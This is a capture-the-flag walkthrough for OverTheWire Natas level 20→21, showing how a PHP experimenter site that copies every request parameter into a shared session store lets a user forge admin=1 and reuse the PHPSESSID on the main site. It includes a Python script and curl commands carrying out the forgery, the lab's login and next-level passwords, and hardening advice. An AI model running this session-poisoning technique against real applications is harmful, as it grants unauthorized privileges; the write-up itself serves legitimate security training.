---
title: "OverTheWire Natas — Level 20 → 21"
description: "A step by step tutorial for OverTheWire Natas Level 20 → 21."
pubDate: "2024-04-09"
slug: "overTheWire-Natas-Level-20-to-21"
category: "Web"
series: "natas"
seriesOrder: 21
difficulty: "Intermediate"
tags: ["overthewire", "web", "php", "cookies-sessions", "auth-bypass"]
officialUrl: "https://overthewire.org/wargames/natas/natas21.html"
comments: true
readingTime: 5
---

## Login

URL: [http://natas21.natas.labs.overthewire.org](http://natas21.natas.labs.overthewire.org)  
Credentials: **natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH**

```bash
# Using curl (optional):
curl -u natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH 
  http://natas21.natas.labs.overthewire.org/
```

![homepage](/assets/images/natas/level-20-to-21/homepage.jpg)

---

## Task

This level presents **two colocated sites** running on the same backend infrastructure:

1. **Main site** (`natas21.natas.labs.overthewire.org`)
   → checks if your session has `admin=1` to show the password.

2. **Experimenter site** (`natas21-experimenter.natas.labs.overthewire.org`)
   → a layout and styling sandbox that lets you write arbitrary session keys into the same session storage.

We’ll exploit the experimenter to insert `admin=1` into our session, then reuse that exact session cookie on the main site.

---

## Under the hood: colocated vhosts and shared session state

On the experimenter site, the PHP source loops over every submitted request parameter and writes it straight into `$_SESSION`:

```php
if(array_key_exists("submit", $_REQUEST)) {
    foreach($_REQUEST as $key => $val) {
        $_SESSION[$key] = $val;
    }
}
```

⚠️ Any key/value pair we pass—not just harmless CSS preferences like `align`, `fontsize`, or `bgcolor`—gets serialized to the session file on disk (typically in PHP's native `key|s:len:"val";` format). If we send `admin=1` alongside `submit`, our session gains `"admin" => "1"`.

Meanwhile, the main site calls `session_start()` and checks:

```php
if ($_SESSION and array_key_exists("admin", $_SESSION) and $_SESSION["admin"] == 1) {
   // print credentials
}
```

Why does a session created on `natas21-experimenter` remain valid on `natas21`? Under the hood, PHP identifies every session purely by the `PHPSESSID` token and resolves it to a file inside `session.save_path` (such as `/var/lib/php/sessions/sess_<PHPSESSID>`). Because both Apache virtual hosts sit on the same machine, share PHP's default `php.ini` configuration (`session.save_handler = files`, `session.name = PHPSESSID`), and read from the exact same `session.save_path` directory without per-vhost overrides (`php_admin_value session.save_path`), **both apps share one flat namespace of sessions**:

```text
  [1] GET natas21-experimenter/?submit=&admin=1
        │
        ├──> writes sess_<ID>:  submit|s:0:"";admin|s:1:"1";
        └──> returns Set-Cookie: PHPSESSID=<ID>
                                      │
                                      ▼
  [2] GET natas21/  (Cookie: PHPSESSID=<ID>)
        │
        ├──> reads same sess_<ID> from shared session.save_path
        └──> $_SESSION["admin"] == 1  ──> reveals natas22 password!
```

So the trick is:
**Forge a session with `admin=1` on the experimenter → reuse that session ID on the main site.**

Two subtle PHP details here are worth keeping in mind for real-world audits:
* **Key existence vs. truthiness:** The experimenter checks `array_key_exists("submit", $_REQUEST)`. That only tests whether the `"submit"` key exists—even an empty string (`submit=`) passes, whereas omitting `submit` skips the loop completely.
* **`$_REQUEST` merges multiple sources:** Because the script reads `$_REQUEST` instead of `$_POST`, both URL query parameters (`GET`) and form bodies (`POST`) work. Under PHP's default `request_order = "GP"`, `POST` overrides `GET` on collisions, while `PHPSESSID` in `$_COOKIE` is handled separately by the session engine.
* **Cookie domain scoping & session file locking:** In HTTP, a `Set-Cookie` without a `Domain` attribute is host-only (locked to `natas21-experimenter...`), whereas one with a parent `Domain` (or manual replay via `-b`) travels across subdomains. Always inspect `Set-Cookie` headers or `s.cookies.get_dict()` if a cross-subdomain hand-off seems stuck. Also, PHP's default file handler holds an exclusive `flock` on `sess_<ID>` from `session_start()` until script shutdown, so sequential requests see the updated `admin` flag immediately while concurrent requests wait on the lock.

---

## Solution

Instead of copying cookies back and forth manually in browser DevTools or Burp, let’s automate the two-step hand-off with Python 🚀:

```python
import requests

URL_MAIN = "http://natas21.natas.labs.overthewire.org/"
URL_EXP = "http://natas21-experimenter.natas.labs.overthewire.org/"
AUTH = ("natas21", "BPhv63cKE1lkQl04cE5CuFTzXe15NfiH")

# Start a session so cookies persist
s = requests.Session()
s.auth = AUTH

# Step 1: Forge admin session on the experimenter page
s.get(URL_EXP, params={"submit": "", "admin": "1"})

# Step 2: Reuse the same cookie on the main site
r = s.get(URL_MAIN)
print(r.text)
```

Running this script prints the HTML response from the main site — including the credentials for the next level 🎉. Notice how `params={"submit": "", "admin": "1"}` encodes `?submit=&admin=1` on the experimenter request, and `s.auth = AUTH` automatically supplies HTTP Basic credentials to both `natas21-experimenter` and `natas21`.

![python-output](/assets/images/natas/level-20-to-21/python-output.jpg)

### Quick `curl` & DevTools alternatives

If you test in a client where cookies aren't shared automatically between sibling hostnames (`natas21-experimenter` vs. `natas21`), grab the `PHPSESSID` returned in `Set-Cookie` and pass it explicitly to the main vhost with `curl -b`:

```bash
# 1. Grab the PHPSESSID set by the experimenter after forging admin=1
SID=$(curl -s -i -u natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH \
  "http://natas21-experimenter.natas.labs.overthewire.org/?submit=&admin=1" \
  | grep -i "Set-Cookie: PHPSESSID=" | sed -E 's/.*PHPSESSID=([^;]+).*/\1/' | tr -d '\r')

# 2. Replay that exact session ID against the main site
curl -s -u natas21:BPhv63cKE1lkQl04cE5CuFTzXe15NfiH \
  -b "PHPSESSID=$SID" "http://natas21.natas.labs.overthewire.org/"
```

You can also do the exact same hand-off directly inside browser DevTools: submit `?submit=&admin=1` on the experimenter page, copy the `PHPSESSID` value from **Application → Cookies**, paste it into the `PHPSESSID` cookie on `natas21.natas.labs.overthewire.org`, and refresh.

---

## Password

```
d8rwGBl0Xslg3b76uh3fEbSlnOUBlozz
```

---

## Troubleshooting

* **Verify before troubleshooting:** Run `curl -i` on the experimenter request to confirm a `Set-Cookie: PHPSESSID=...` header actually came back; if Apache or PHP failed to write the session, you'll see an error or missing cookie immediately.
* **Still a regular user?** → Ensure you call the **experimenter** with `?submit&admin=1` (or `?submit=&admin=1`) before requesting the main site. Without `submit` present in `$_REQUEST`, the `foreach` loop never executes.
* **Session not carried over?** → Make sure you use the same `requests.Session()` (or pass the exact `PHPSESSID` value manually) so cookies persist across both hosts. In a browser, inspect DevTools → Application → Cookies on both domains to verify both requests send the identical `PHPSESSID`.
* **Expired or `401 Unauthorized`?** → Just rerun the script; it will forge a fresh session. Double-check that your HTTP Basic Auth credentials belong to `natas21`, not an earlier level.

---

## Hardening note

Colocating multiple apps, staging sandboxes, or microservices behind a shared session store (one `/var/lib/php/sessions` directory, shared Redis database, or shared Memcached pool) collapses trust boundaries between them. Any low-privilege feature on a secondary subdomain can tamper with privileged session keys that the primary application trusts implicitly.

To prevent cross-app session poisoning in real deployments:

* **Isolate session storage per vhost:** Configure separate `session.save_path` directories (or dedicated Redis key prefixes / DB indices) and distinct `session_name()` values for each application.
* **Never mass-assign `$_REQUEST` into `$_SESSION`:** Replace `foreach ($_REQUEST as $key => $val)` with an explicit allowlist of safe keys such as `["align", "fontsize", "bgcolor"]`, and avoid reading `$_REQUEST` altogether when only `POST` form submissions should mutate state.
* **Harden cookie and context boundaries:** Scope cookies tightly with `SameSite`, `HttpOnly`, and `Secure` flags, and bind an application/audience identifier inside the session payload so tokens forged on one service are rejected by another.

---

**Nice work 🎉** You chained two colocated apps: one to **set arbitrary session values**, the other to **trust them blindly**. That gave you the credentials for **natas22**.

---

## Thanks for reading!

Until next time — **Otsumachi!!** 💖☄️✨

![Cinema](/assets/images/advice/cinema.gif)
